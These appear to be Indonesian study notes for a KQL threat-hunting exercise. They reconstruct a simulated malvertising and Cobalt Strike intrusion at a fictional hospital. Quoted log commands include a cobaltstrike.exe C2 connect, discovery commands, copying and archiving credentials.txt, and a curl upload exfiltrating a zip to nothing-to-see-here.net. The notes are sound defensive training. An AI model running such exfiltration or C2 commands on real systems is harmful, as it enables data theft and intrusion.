# Notes - Section 2: Sharks in the hospital water

## Schema tables
Sama kayak di [KQL 101](../../kql-101-introduction-to-kusto-query-language/section-1-tables-ladders-and-data/notes.md) & [Section 1](../section-1-crypto-but-the-bad-kind/notes.md) — database JoJo's Hospital:
- `AuthenticationEvents` — timestamp, hostname, src_ip, user_agent, username, result, password_hash, description
- `Email` — timestamp, sender, reply_to, recipient, subject, verdict, link
- `Employees` — hire_date, name, user_agent, ip_addr, email_addr, company_domain, username, role, hostname
- `FileCreationEvents` — timestamp, hostname, username, sha256, path, filename, process_name
- `InboundNetworkEvents` — timestamp, method, src_ip, user_agent, url, status_code
- `NetworkFlow` — timestamp, src_ip, src_port, dest_ip, dest_port, protocol, bytes
- `OutboundNetworkEvents` — timestamp, method, src_ip, user_agent, url
- `PassiveDns` — timestamp, ip, domain
- `ProcessEvents` — timestamp, parent_process_name, parent_process_hash, process_commandline, process_name, process_hash, hostname, username
- `SecurityAlerts` — timestamp, alert_type, severity, description, indicators (dynamic)

## Fakta penting dari narasi
- Initial access: stolen credentials milik **Anthony Davis** (username `andavis`), dibeli attacker dari hacker lain (bukan hasil phishing/brute-force langsung).
- Vektor awal kemungkinan: malvertising — sponsored Google search result buat "Raising Cane's" (resto ayam di seberang JoJo's Hospital, populer di staff) yang nunjuk ke domain typo-squat **raisinkanes.com** (bukan domain resto asli, ilang huruf "g").
- Domain resmi Raising Cane's: **raisingcanes.com**.
- 26 request `OutboundNetworkEvents` ke domain palsu `raisinkanes.com`, dari banyak IP internal berbeda — bukan cuma Anthony Davis, banyak staff lain juga sempet akses.
- Dari 26 request itu, cuma **24 unique employee** (distinct `src_ip`) — berarti ada 2 request "duplikat" dari orang yang sama klik iklannya lebih dari sekali.
- `raisinkanes.com` nge-redirect lewat parameter URL ke domain jahat ke-2: `https://raisinkanes.com?redirect=nothing-to-see-here.net` — chain redirect: ad palsu → typo-squat domain → domain redirect (**nothing-to-see-here.net**).
- Ada domain redirect lain juga: **totally-legit-domain.com** — berarti attacker pakai beberapa domain redirect berbeda (gak cuma 1), kemungkinan buat A/B test korban atau evasion.
- `totally-legit-domain.com` nge-serve file **Raisin_Kane_Promo_Offer.docx** (9 request download, path beda-beda tapi nama file sama) — kemungkinan malicious docx (macro-laden) buat tahap selanjutnya dari infeksi.
- Domain yang sama juga nge-serve file **Raisin_Kane_Free_Meal_Voucher.pdf** — lure kedua (selain docx) buat mancing korban download/buka file.
- Korban PERTAMA download `Raisin_Kane_Promo_Offer.docx` (2024-05-01 09:56:50 UTC): hostname **RQJQ-MACHINE**, username **evbrowne**, path `C:\Users\evbrowne\Downloads\...`, lewat `chrome.exe`, sha256 = `bd886046266b909a8ca5f19f16e5606baf73194a70632c81fdc44ef39ba29712` — ini beda orang dari Anthony Davis, jadi evbrowne kemungkinan korban awal rantai infeksi malvertising ini.
- Langsung setelah docx di-download, file **cobaltstrike.exe** (C2 beacon framework) di-drop di `C:\ProgramData\cobaltstrike.exe` di host yang sama. Di `ProcessEvents` kelihatan dieksekusi dengan `--connect 93.238.22.122:50050` (C2 IP). Parent process yang nge-drop/nge-trigger-nya (apakah macro docx atau mekanisme lain) belum kekonfirmasi jelas dari data yang udah dicek — perlu digali lagi kalau soal berikutnya minta.
- Docx dibuka pakai `"C:\Program Files\Microsoft Office\Office16\WINWORD.EXE" "C:\Users\evbrowne\Downloads\Raisin_Kane_Promo_Offer.docx"` — kemungkinan macro di docx ini yang jadi trigger awal drop `cobaltstrike.exe` (perlu dicek parent_process_hash di row cobaltstrike.exe match hash WINWORD ini atau enggak).
- `cobaltstrike.exe` connect ke C2 IP **93.238.22.122** (port 50050) — C2 server attacker buat RQJQ-MACHINE.
- Discovery command chain (2-4 Mei 2024, via `cmd.exe` di RQJQ-MACHINE), urutannya: `systeminfo` → `ipconfig /all` → `netstat -an` → `net user` → `net localgroup administrators` → `net view`.
- Setelah discovery di RQJQ-MACHINE (evbrowne), attacker lateral move ke mesin Anthony Davis — **AMFB-MACHINE** (konfirmasi ulang dari Section 1, via `Employees | where username == "andavis"`).
- Di AMFB-MACHINE pola serangan yang sama kejadian: WINWORD.EXE (macro docx, 2024-05-14 12:05:45 UTC) → drop `cobaltstrike.exe` → `cmd.exe` jalanin `cobaltstrike.exe --connect 93.238.22.123:50050` (2024-05-14 12:24:45 UTC). **Catatan: IP ini beda 1 digit terakhir** dari C2 IP di RQJQ-MACHINE (`93.238.22.122`) — attacker punya beberapa C2 IP dalam 1 subnet/block yang sama.
- Pola WINWORD.EXE → cobaltstrike.exe ini ngejawab pertanyaan terbuka di Q14 (Section 2) soal gimana cobaltstrike ke-drop di RQJQ-MACHINE — kemungkinan besar mekanismenya sama (macro docx).
- Di AMFB-MACHINE (13-17 Mei), attacker download & jalanin network scanning tool: **advanced-ip-scanner.exe** — buat pemetaan jaringan rumah sakit lebih luas (lanjutan dari discovery command manual sebelumnya).
- Rangkaian command penting di AMFB-MACHINE (query `ProcessEvents | where hostname == "AMFB-MACHINE" | where timestamp >= todatetime("2024-05-14 12:05:45+00:00")`), urut kejadian:
  1. `advanced-ip-scanner.exe /silent` (dari `C:\Users\andavis\Downloads\`)
  2. `copy C:\Users\andavis\Documents\network_diagrams.pdf \\jojos-hospital.org\backup\network_diagrams.pdf`
  3. `copy C:\Users\andavis\Documents\credentials.txt \\jojos-hospital.org\backup\credentials.txt` — **ada file credentials.txt juga yang dicopy!**
  4. `powershell Compress-Archive -Path C:\Users\andavis\Documents\network_diagrams.pdf, C:\Users\andavis\Documents\credentials.txt ...` (compress jadi 1 archive)
  5. Command **ter-reverse/obfuscated** (string dibalik): kalau dibalik jadi `cmd.exe /c copy \\jojoshospital.org\itdepartment\shared\important_network_info.zip C:\Users\andavis\Desktop\important_network_info.zip`
  6. `curl -F "file=@C:\Users\andavis\Desktop\important_network_info.zip" https://nothing-to-see-here.net/upload` — exfil final ke domain **nothing-to-see-here.net** (domain yang sama dari Q6, chain redirect raisinkanes!) — konfirmasi akhir di Q26.
- **KESIMPULAN AKHIR (Q27):** ini serangan 2-stage dengan 2 kelompok beda:
  1. **SharkFin7** — access broker, masuk lewat malvertising (fake ad Raising Cane's → raisinkanes.com → redirect chain → cobaltstrike), lateral movement, nyuri data (network diagram, credentials), lalu JUAL akses yang udah didapet.
  2. **Lock Byte** — ransomware operator, BELI akses dari SharkFin7 (pakai credentials Anthony Davis), lalu deploy ransomware (enkripsi 6420 file) + double extortion (ancem sebar data pasien).
